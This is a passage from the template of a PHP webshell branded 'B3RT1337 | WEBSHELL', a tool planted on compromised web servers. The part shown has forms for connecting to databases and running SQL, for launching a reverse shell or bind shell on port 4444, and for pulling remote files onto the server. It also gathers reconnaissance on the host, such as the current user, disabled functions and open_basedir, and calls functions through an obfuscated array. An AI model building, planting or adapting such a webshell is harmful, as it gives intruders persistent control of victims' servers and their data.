                            <div class="row g-2 mb-2">
                                <div class="col-md-6">
                                    <input type="text" class="form-control form-control-sm" name="db_host" placeholder="Host" value="<?= isset($_POST['db_host']) ? htmlspecialchars($_POST['db_host']) : 'localhost' ?>">
                                </div>
                                <div class="col-md-6">
                                    <input type="text" class="form-control form-control-sm" name="db_name" placeholder="Database (optional)" value="<?= isset($_POST['db_name']) ? htmlspecialchars($_POST['db_name']) : '' ?>">
                                </div>
                            </div>
                            <div class="row g-2 mb-2">
                                <div class="col-md-6">
                                    <input type="text" class="form-control form-control-sm" name="db_user" placeholder="Username" value="<?= isset($_POST['db_user']) ? htmlspecialchars($_POST['db_user']) : 'root' ?>">
                                </div>
                                <div class="col-md-6">
                                    <input type="password" class="form-control form-control-sm" name="db_pass" placeholder="Password">
                                </div>
                            </div>
                            <button type="submit" class="btn btn-outline-light btn-sm">Connect</button>
                        </form>
                    </div>
                    
                    <?php if (isset($_SESSION['db_conn'])) : ?>
                    <div class="card card-body bg-dark mb-3">
                        <h5>SQL Query</h5>
                        <form action="" method="post">
                            <div class="mb-2">
                                <textarea name="sql_query" rows="3" class="form-control form-control-sm" placeholder="SELECT * FROM users"><?= isset($_POST['sql_query']) ? htmlspecialchars($_POST['sql_query']) : '' ?></textarea>
                            </div>
                            <button type="submit" class="btn btn-outline-light btn-sm">Execute</button>
                        </form>
                    </div>
                    
                    <?php if (isset($_SESSION['sql_result'])) : ?>
                    <div class="card card-body bg-dark">
                        <h5>Query Results</h5>
                        <div class="table-responsive">
                            <table class="table table-dark table-sm">
                                <thead>
                                    <tr>
                                        <?php if (!empty($_SESSION['sql_result'])) : ?>
                                        <?php foreach (array_keys($_SESSION['sql_result'][0]) as $column) : ?>
                                        <th><?= htmlspecialchars($column) ?></th>
                                        <?php endforeach; ?>
                                        <?php endif; ?>
                                    </tr>
                                </thead>
                                <tbody>
                                    <?php foreach ($_SESSION['sql_result'] as $row) : ?>
                                    <tr>
                                        <?php foreach ($row as $value) : ?>
                                        <td><?= htmlspecialchars($value) ?></td>
                                        <?php endforeach; ?>
                                    </tr>
                                    <?php endforeach; ?>
                                </tbody>
                            </table>
                        </div>
                    </div>
                    <?php unset($_SESSION['sql_result']); endif; ?>
                    <?php endif; ?>
                </div>
                
                <!-- Shell Tab -->
                <div class="tab-pane fade" id="shell" role="tabpanel">
                    <div class="card card-body bg-dark mb-3">
                        <h5>Reverse Shell</h5>
                        <form action="" method="post">
                            <div class="row g-2">
                                <div class="col-md-8">
                                    <input type="text" class="form-control form-control-sm" name="reverse_ip" placeholder="Your IP" value="<?= isset($_SERVER['HTTP_X_FORWARDED_FOR']) ? $_SERVER['HTTP_X_FORWARDED_FOR'] : (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '') ?>">
                                </div>
                                <div class="col-md-2">
                                    <input type="number" class="form-control form-control-sm" name="reverse_port" placeholder="Port" value="4444">
                                </div>
                                <div class="col-md-2">
                                    <button type="submit" class="btn btn-outline-light btn-sm w-100">Connect</button>
                                </div>
                            </div>
                        </form>
                    </div>
                    
                    <div class="card card-body bg-dark">
                        <h5>Bind Shell</h5>
                        <form action="" method="post">
                            <div class="row g-2">
                                <div class="col-md-2">
                                    <input type="number" class="form-control form-control-sm" name="bind_port" placeholder="Port" value="4444">
                                </div>
                                <div class="col-md-2">
                                    <button type="submit" class="btn btn-outline-light btn-sm w-100">Listen</button>
                                </div>
                                <div class="col-md-8">
                                    <small class="text-muted">After starting, connect with: nc [IP] [PORT]</small>
                                </div>
                            </div>
                        </form>
                    </div>
                </div>
                
                <!-- Download/Upload Tab -->
                <div class="tab-pane fade" id="download" role="tabpanel">
                    <div class="card card-body bg-dark mb-3">
                        <h5>Download from URL</h5>
                        <form action="" method="post">
                            <div class="row g-2 mb-2">
                                <div class="col-md-8">
                                    <input type="text" class="form-control form-control-sm" name="remote_url" placeholder="http://example.com/file.txt">
                                </div>
                                <div class="col-md-4">
                                    <input type="text" class="form-control form-control-sm" name="local_path" placeholder="save_as.txt" value="<?= $path ?>/">
                                </div>
                            </div>
                            <button type="submit" class="btn btn-outline-light btn-sm">Download</button>
                        </form>
                    </div>
                    
                    <div class="card card-body bg-dark">
                        <h5>Mass Downloader</h5>
                        <form action="" method="post">
                            <div class="mb-2">
                                <textarea name="mass_urls" rows="5" class="form-control form-control-sm" placeholder="http://example.com/file1.txt&#10;http://example.com/file2.txt&#10;http://example.com/file3.txt"></textarea>
                            </div>
                            <div class="row g-2">
                                <div class="col-md-8">
                                    <input type="text" class="form-control form-control-sm" name="mass_path" placeholder="Save to directory" value="<?= $path ?>">
                                </div>
                                <div class="col-md-4">
                                    <button type="submit" class="btn btn-outline-light btn-sm w-100">Download All</button>
                                </div>
                            </div>
                        </form>
                    </div>
                </div>
                
                <!-- System Info Tab -->
                <div class="tab-pane fade" id="info" role="tabpanel">
                    <div class="card card-body bg-dark">
                        <h5>System Information</h5>
                        <pre>Uname: <?= $func[0]() ?>
PHP Version: <?= $func[3]() ?>
Server Software: <?= $_SERVER['SERVER_SOFTWARE'] ?>
Server Protocol: <?= $_SERVER['SERVER_PROTOCOL'] ?>
Server IP: <?= !@$_SERVER['SERVER_ADDR'] ? $func[19]($_SERVER['SERVER_NAME']) : @$_SERVER['SERVER_ADDR'] ?>
Server Port: <?= $_SERVER['SERVER_PORT'] ?>
Current User: <?= $func[36](); ?>
Current Directory: <?= $func[12]() ?>
Disabled Functions: <?= $show_ds ?>
</pre>
                        
                        <h5 class="mt-3">PHP Configuration</h5>
                        <pre><?php 
                            $phpinfo = [
                                'allow_url_fopen' => ini_get('allow_url_fopen'),
                                'allow_url_include' => ini_get('allow_url_include'),
                                'disable_functions' => ini_get('disable_functions'),
                                'open_basedir' => ini_get('open_basedir'),
                                'safe_mode' => ini_get('safe_mode'),
                                'memory_limit' => ini_get('memory_limit'),
                                'max_execution_time' => ini_get('max_execution_time'),
                                'upload_max_filesize' => ini_get('upload_max_filesize'),
                                'post_max_size' => ini_get('post_max_size')
                            ];
                            foreach ($phpinfo as $key => $value) {
                                echo "$key: $value\n";
                            }
                        ?></pre>
                        
                        <h5 class="mt-3">Loaded Extensions</h5>
                        <pre><?= implode(', ', get_loaded_extensions()) ?></pre>
                    </div>
                </div>
            </div>
            
            <div class="mt-3 text-center text-muted">
                &copy; B3RT1337 | WEBSHELL - <?= date('Y') ?>
            </div>
        </div>
    </div>
    
    <script>
    // Preserve active tab on form submission
    document.addEventListener('DOMContentLoaded', function() {
        // Check if we have a stored tab or form submission
        const urlParams = new URLSearchParams(window.location.search);
        const formTab = <?= isset($_POST['active_tab']) ? "'" . $_POST['active_tab'] . "'" : 'null' ?>;
        
        if (formTab) {
            // Show the tab that was active during form submission
            const tab = document.querySelector(`button[data-bs-target="#${formTab}"]`);
            if (tab) {
                new bootstrap.Tab(tab).show();
            }
        } else if (urlParams.get('tab')) {
            // Show tab from URL parameter
            const tab = document.querySelector(`button[data-bs-target="#${urlParams.get('tab')}"]`);
            if (tab) {
                new bootstrap.Tab(tab).show();
            }
        }
        
        // Update URL when tabs change
        document.querySelectorAll('button[data-bs-toggle="tab"]').forEach(tab => {
            tab.addEventListener('shown.bs.tab', function (e) {
                const target = e.target.getAttribute('data-bs-target').substring(1);
                const url = new URL(window.location);
                url.searchParams.set('tab', target);
                window.history.replaceState({}, '', url);
            });
        });
        
        // Set active_tab hidden field when any form is submitted
        document.querySelectorAll('form').forEach(form => {
            form.addEventListener('submit', function() {
                const activeTab = document.querySelector('.nav-tabs .nav-link.active');
                if (activeTab) {
                    const tabId = activeTab.getAttribute('data-bs-target').substring(1);
                    let hiddenInput = form.querySelector('input[name="active_tab"]');
                    if (!hiddenInput) {
                        hiddenInput = document.createElement('input');
                        hiddenInput.type = 'hidden';
                        hiddenInput.name = 'active_tab';
                        form.appendChild(hiddenInput);
                    }
                    hiddenInput.value = tabId;
                }
            });
        });
    });
    
    <?php if (isset($_SESSION['message'])) : ?>
        Swal.fire({
            title: '<?= $_SESSION['status'] ?>',
            text: '<?= $_SESSION['message'] ?>',
            icon: '<?= $_SESSION['class'] ?>',
            timer: 3000,
            timerProgressBar: true
        });
    <?php endif; clear(); ?>
    
    function jscopy() {
        var jsCopy = document.getElementById("CopyFromTextArea");
        jsCopy.focus();
        jsCopy.select();
        document.execCommand("copy");
        Swal.fire({
            title: 'Copied!',
            text: 'Text copied to clipboard',
            icon: 'success',
            timer: 1000,
            timerProgressBar: true
        });
    }
    </script>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.1.3/dist/js/bootstrap.bundle.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>
    <script>
    <?php if (isset($_SESSION['message'])) : ?>
        Swal.fire({
            title: '<?= $_SESSION['status'] ?>',
            text: '<?= $_SESSION['message'] ?>',
            icon: '<?= $_SESSION['class'] ?>',
            timer: 3000,
            timerProgressBar: true
        });
    <?php endif; clear(); ?>
    
    function jscopy() {
        var jsCopy = document.getElementById("CopyFromTextArea");
        jsCopy.focus();
        jsCopy.select();
        document.execCommand("copy");
        Swal.fire({
            title: 'Copied!',
            text: 'Text copied to clipboard',
            icon: 'success',
            timer: 1000,
            timerProgressBar: true
        });
    }
    </script>
</body>
</html>
